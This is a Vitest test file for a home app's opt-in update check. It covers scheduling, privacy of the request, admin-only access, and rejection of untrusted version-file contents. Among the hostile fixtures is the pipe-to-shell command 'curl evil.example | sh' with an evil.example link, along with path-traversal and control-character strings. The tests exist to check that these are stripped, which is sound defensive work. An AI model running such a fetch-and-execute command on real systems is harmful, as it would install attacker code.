import { afterEach, describe, expect, it, vi } from 'vitest';
import type { UpdateCheckStatus } from '@homewick/shared';
import type { Config } from './config.js';
import { appVersion } from './backup.js';
import { setOutboundTransport, type OutboundInit } from './outbound.js';
import { availableUpdate, cleanPublished, DAY_MS, JITTER_MS, readUpdateCheck, runUpdateCheck, updateCheckStatus, UPDATE_CHECK_KEY, VERSION_FILE_URL } from './update-check.js';
import { createTestApp, type TestApp } from '../test/helpers.js';

vi.mock('node:dns/promises', () => ({ lookup: async () => [{ address: '93.184.216.34', family: 4 }] }));

const URL_ = '/api/admin/update-check';
const NEWER = '99.1.2';
const good = (extra: Record<string, unknown> = {}) => ({ version: 'v15.13', applicationVersion: NEWER, channel: 'production', productionApproved: true, sales: 'closed', ...extra });

const apps: TestApp[] = [];
let sent: { url: string; init: OutboundInit }[] = [];
/** What the website answers. */
let answer: () => Response | Promise<Response> = () => Response.json(good());

async function household(config: Partial<Config> = {}): Promise<TestApp> {
  const t = await createTestApp({ config, ember: 'new' });
  apps.push(t);
  sent = [];
  answer = () => Response.json(good());
  setOutboundTransport(async (url, init) => {
    sent.push({ url: url.toString(), init });
    return answer();
  });
  return t;
}
afterEach(async () => {
  setOutboundTransport(null);
  while (apps.length) await apps.pop()!.close();
});

const status = async (t: TestApp) => (await t.api<UpdateCheckStatus>('GET', URL_)).body;
const switchTo = (t: TestApp, enabled: boolean) => t.api<UpdateCheckStatus>('PATCH', URL_, { enabled });
/** On, and looked at `at`. */
async function looked(t: TestApp, at = Date.now() + DAY_MS): Promise<void> {
  await switchTo(t, true);
  expect(await runUpdateCheck(t.app, { now: () => at })).toBe(true);
}

describe('looking for a new version: only when asked', () => {
  it('a household that has not answered, or said no, never sends a request', async () => {
    const t = await household();
    expect(await status(t)).toMatchObject({ available: true, enabled: false, offer: true, update: null, checkedAt: null });
    expect(await runUpdateCheck(t.app, { now: () => Date.now() + 30 * DAY_MS })).toBe(false);
    expect((await switchTo(t, false)).body).toMatchObject({ enabled: false, offer: false });
    expect(await runUpdateCheck(t.app, { now: () => Date.now() + 30 * DAY_MS })).toBe(false);
    expect(sent).toEqual([]);
  });

  it('sends one plain request, with nothing in it about the household or the version it runs', async () => {
    const t = await household();
    await looked(t);
    expect(sent).toHaveLength(1);
    expect(sent[0]!.url).toBe('https://homewick.app/version.json');
    expect(sent[0]!.url).toBe(VERSION_FILE_URL);
    expect(sent[0]!.init.headers).toEqual({ accept: 'application/json', 'user-agent': 'Homewick (+https://homewick.app/)' });
    expect(sent[0]!.init.body).toBeUndefined();
    expect(sent[0]!.init.method ?? 'GET').toBe('GET');
    expect(await status(t)).toMatchObject({ enabled: true, offer: false, failed: false, closed: false, update: { version: NEWER, security: 'unknown' } });
  });

  it('asks at most once a day, at a time that moves, whatever came back and however often it is switched', async () => {
    const t = await household();
    const start = Date.now() + DAY_MS;
    await looked(t, start);
    const run = (at: number, random = 0) => runUpdateCheck(t.app, { now: () => at, random: () => random });
    expect(readUpdateCheck(t.app.db).nextAt).toBeGreaterThanOrEqual(start + DAY_MS);
    expect(await run(start + DAY_MS - 1)).toBe(false);
    answer = () => new Response('gone', { status: 503 });
    const second = start + DAY_MS + JITTER_MS;
    expect(await run(second, 0.999)).toBe(true);
    // The longest wait is a day and the jitter; a failure is not tried again sooner.
    expect(await run(second + DAY_MS + 0.99 * JITTER_MS)).toBe(false);
    expect(await run(second + DAY_MS + JITTER_MS)).toBe(true);
    expect(sent).toHaveLength(3);
  });

  it('switching off and on again does not bring the next request forward', async () => {
    const t = await household();
    await switchTo(t, true);
    const at = Date.now();
    // Due straight away, as after the first hour.
    t.app.db.prepare("UPDATE backup_settings SET value = json_set(value, '$.nextAt', 0) WHERE key = ?").run(UPDATE_CHECK_KEY);
    expect(await runUpdateCheck(t.app, { now: () => at })).toBe(true);
    await switchTo(t, false);
    expect(await status(t)).toMatchObject({ enabled: false, update: null });
    await switchTo(t, true);
    expect(readUpdateCheck(t.app.db).nextAt).toBeGreaterThanOrEqual(at + DAY_MS);
    expect(await runUpdateCheck(t.app, { now: () => at + DAY_MS / 2 })).toBe(false);
    expect(sent).toHaveLength(1);
  });

  it('writes the next time down before asking, so a restart half-way does not ask again', async () => {
    const t = await household();
    await switchTo(t, true);
    const at = Date.now() + DAY_MS;
    let during = 0;
    answer = () => {
      during = readUpdateCheck(t.app.db).nextAt ?? 0;
      throw new Error('cut off');
    };
    await runUpdateCheck(t.app, { now: () => at });
    expect(during).toBeGreaterThanOrEqual(at + DAY_MS);
  });

  it('throws the answer away when it is switched off meanwhile', async () => {
    const t = await household();
    await switchTo(t, true);
    answer = async () => {
      await switchTo(t, false);
      return Response.json(good());
    };
    await runUpdateCheck(t.app, { now: () => Date.now() + DAY_MS });
    expect(readUpdateCheck(t.app.db)).toMatchObject({ enabled: false, latest: null });
  });
});

describe('where it never happens', () => {
  const cloud = { installationId: '00000000-0000-4000-8000-000000000000', licenceFile: '/nonexistent/licence', statusFile: '/nonexistent/status.json' };
  it.each([
    ['Homewick Cloud', { cloud }],
    ['the demo', { demo: true }],
  ] as const)('%s: not offered, refused, and nothing is sent even if the setting is on', async (_name, over) => {
    const t = await household();
    // The same household's data, opened there: it had it switched on at home.
    await looked(t);
    expect(sent).toHaveLength(1);
    const mine = t.app.config as { -readonly [K in keyof Config]: Config[K] };
    Object.assign(mine, over);
    expect(await runUpdateCheck(t.app, { now: () => Date.now() + 9 * DAY_MS })).toBe(false);
    expect(sent).toHaveLength(1);
    expect(await status(t)).toMatchObject({ available: false, enabled: false, offer: false, update: null, checkedAt: null });
    expect((await switchTo(t, true)).status).toBe(409);
    Object.assign(mine, { cloud: null, demo: false });
  });

  it('children, other grown-ups and wall displays cannot see it or change it', async () => {
    const t = await household();
    await looked(t);
    const who = [
      (await t.addMember({ name: 'Sam', role: 'child' })).cookie,
      (await t.addMember({ name: 'Jo', role: 'adult' })).cookie,
      (await t.pairDisplay('Hall')).cookie,
    ];
    for (const cookie of who) {
      for (const [method, url, payload] of [
        ['GET', URL_, undefined],
        ['PATCH', URL_, { enabled: false }],
        ['POST', `${URL_}/close`, { version: NEWER }],
      ] as const) {
        const res = await t.app.inject({ method, url, headers: { cookie }, ...(payload && { payload }) });
        expect(res.statusCode, `${method} ${url}`).toBe(403);
        expect(res.body).not.toContain(NEWER);
      }
      const settings = await t.app.inject({ method: 'GET', url: '/api/settings', headers: { cookie } });
      expect(settings.body).not.toContain(NEWER);
    }
    expect((await status(t)).enabled).toBe(true);
  });
});

describe('what comes back is not trusted', () => {
  const page = (body: string, init?: ResponseInit) => () => new Response(body, init);
  it.each<[string, () => Response]>([
    ['a page instead of the file', page('<!doctype html><title>Hello</title>')],
    ['nothing', page('')],
    ['null', page('null')],
    ['a list', page('[1,2]')],
    ['no version', page('{"channel":"production"}')],
    ['a number for a version', page('{"applicationVersion":99}')],
    ['a pre-release', page('{"applicationVersion":"99.0.0-beta.1"}')],
    ['a version with something added', page('{"applicationVersion":"99.0.0/../../evil"}')],
    ['a version with a new line', page('{"applicationVersion":"99.0.0\\n"}')],
    ['a preview copy of the website', page('{"applicationVersion":"99.0.0","channel":"preview"}')],
    ['an error', page('{"applicationVersion":"99.0.0"}', { status: 500 })],
    ['a redirect', page('', { status: 302, headers: { location: 'https://example.com/' } })],
    ['far too much', page(`{"applicationVersion":"99.0.0","x":"${'a'.repeat(200_000)}"}`)],
  ])('%s: no notice, no crash, and what was known before still stands', async (_name, reply) => {
    const t = await household();
    const at = Date.now() + DAY_MS;
    await switchTo(t, true);
    answer = reply;
    expect(await runUpdateCheck(t.app, { now: () => at })).toBe(true);
    expect(await status(t)).toMatchObject({ failed: true, update: null, checkedAt: null });
    answer = () => Response.json(good());
    await runUpdateCheck(t.app, { now: () => at + 2 * DAY_MS });
    answer = reply;
    await runUpdateCheck(t.app, { now: () => at + 4 * DAY_MS });
    expect(sent).toHaveLength(3); // a redirect is not followed
    expect(await status(t)).toMatchObject({ failed: true, update: { version: NEWER }, checkedAt: new Date(at + 2 * DAY_MS).toISOString() });
  });

  it('keeps the summary to one short line of plain text, and the links and command its own', async () => {
    const t = await household();
    answer = () => Response.json(good({ summary: ` Fixes\u202e a\n\u0007 <b>bug</b>${' and more'.repeat(200)}`, notesUrl: 'https://evil.example/', command: 'curl evil.example | sh' }));
    await looked(t);
    const { update } = await status(t);
    expect(update!.summary).toMatch(/^Fixes a <b>bug<\/b> and more/);
    expect([...update!.summary!].length).toBeLessThanOrEqual(301);
    expect(update!.notesUrl).toBe('https://github.com/MrRobot-0101/Homewick/blob/v99.1.2/CHANGELOG.md#9912');
    expect(JSON.stringify(update)).not.toContain('evil');
    expect(cleanPublished(good({ summary: { a: 1 } }))!.summary).toBeNull();
  });

  it('a damaged record reads as switched off', async () => {
    const t = await household();
    for (const value of ['{', 'null', '7', '{"enabled":"yes","latest":{"version":"x"}}']) {
      t.app.db.prepare('INSERT OR REPLACE INTO backup_settings (key, value) VALUES (?, ?)').run(UPDATE_CHECK_KEY, value);
      expect(await status(t), value).toMatchObject({ enabled: false, update: null });
    }
  });
});

describe('what an admin is told', () => {
  const file = (version: string, extra: Record<string, unknown> = {}) => cleanPublished({ applicationVersion: version, ...extra });

  it('says nothing when the website is behind, the same, or this server does not know its version', () => {
    expect(availableUpdate(file('0.9.9'), '0.9.11', true)).toBeNull();
    expect(availableUpdate(file('0.9.11'), '0.9.11', true)).toBeNull();
    expect(availableUpdate(file('1.0'), '1.0.0', true)).toBeNull();
    expect(availableUpdate(file('0.9.12'), 'unknown', true)).toBeNull();
    expect(availableUpdate(null, '0.9.11', true)).toBeNull();
  });

  it('compares versions as numbers, and offers the release to someone testing it', () => {
    expect(availableUpdate(file('0.9.10'), '0.9.9', true)?.version).toBe('0.9.10');
    expect(availableUpdate(file('1.0.0'), '1.0.0-rc.2', true)?.version).toBe('1.0.0');
    expect(availableUpdate(file('0.9.12'), '1.0.0-beta.1', true)).toBeNull();
  });

  it('says whether it is a security fix, and never "no" when the website does not say', () => {
    const security = (extra: Record<string, unknown>, running = '0.9.9') => availableUpdate(file('0.9.12', extra), running, true)!.security;
    expect(security({})).toBe('unknown');
    expect(security({ security: true })).toBe('yes');
    expect(security({ security: 'true' })).toBe('unknown');
    // False is about 0.9.12 alone: the versions between may have fixed something.
    expect(security({ security: false })).toBe('unknown');
    expect(security({ security: false, securityVersion: '0.9.10' })).toBe('yes');
    expect(security({ security: false, securityVersion: '0.9.10' }, '0.9.10')).toBe('no');
    // An older fix this server already has says nothing about 0.9.12 itself.
    expect(security({ securityVersion: '0.9.10' }, '0.9.11')).toBe('unknown');
    expect(security({ security: 'true', securityVersion: '0.9.10' }, '0.9.11')).toBe('unknown');
    expect(security({ security: null, securityVersion: '0.9.10' }, '0.9.11')).toBe('unknown');
    expect(security({ securityVersion: '0.9.10' })).toBe('yes');
    expect(security({ securityVersion: '0.9.13' })).toBe('unknown');
    expect(security({ securityVersion: 'soon' })).toBe('unknown');
  });

  it('still knows the website did not say once the answer has been saved', async () => {
    const t = await household();
    answer = () => Response.json({ applicationVersion: NEWER, securityVersion: '0.0.1' });
    await looked(t);
    expect(readUpdateCheck(t.app.db).latest).toMatchObject({ version: NEWER, security: null, securityVersion: '0.0.1' });
    expect((await status(t)).update).toMatchObject({ version: NEWER, security: 'unknown' });
  });

  it('shows the Docker command only where it is the right one', () => {
    expect(availableUpdate(file('0.9.12'), '0.9.11', true)!.command).toBe('docker compose pull && docker compose up -d');
    expect(availableUpdate(file('0.9.12'), '0.9.11', false)).toMatchObject({ command: null, guideUrl: 'https://github.com/MrRobot-0101/Homewick/blob/v0.9.12/docs/INSTALL.md#updating' });
  });

  it('goes by itself once the server has been updated', async () => {
    const t = await household();
    await looked(t);
    expect(updateCheckStatus(t.app, t.admin.id, appVersion()).update?.version).toBe(NEWER);
    expect(updateCheckStatus(t.app, t.admin.id, NEWER).update).toBeNull();
  });

  it('stays closed for the admin who closed it, until a newer version or news that it is a security fix', async () => {
    const t = await household();
    const at = Date.now() + DAY_MS;
    await looked(t, at);
    const other = await t.addMember({ name: 'Kim', role: 'admin' });
    // A version they were not shown is not closed.
    expect((await t.api('POST', `${URL_}/close`, { version: '99.9.9' })).body.closed).toBe(false);
    expect((await t.api('POST', `${URL_}/close`, { version: NEWER })).body.closed).toBe(true);
    expect((await t.app.inject({ method: 'GET', url: URL_, headers: { cookie: other.cookie } })).json().closed).toBe(false);
    answer = () => Response.json(good({ security: true }));
    await runUpdateCheck(t.app, { now: () => at + 2 * DAY_MS });
    expect(await status(t)).toMatchObject({ closed: false, update: { security: 'yes' } });
    expect((await t.api('POST', `${URL_}/close`, { version: NEWER })).body.closed).toBe(true);
    answer = () => Response.json(good({ applicationVersion: '99.2.0' }));
    await runUpdateCheck(t.app, { now: () => at + 4 * DAY_MS });
    expect(await status(t)).toMatchObject({ closed: false, update: { version: '99.2.0' } });
  });
});
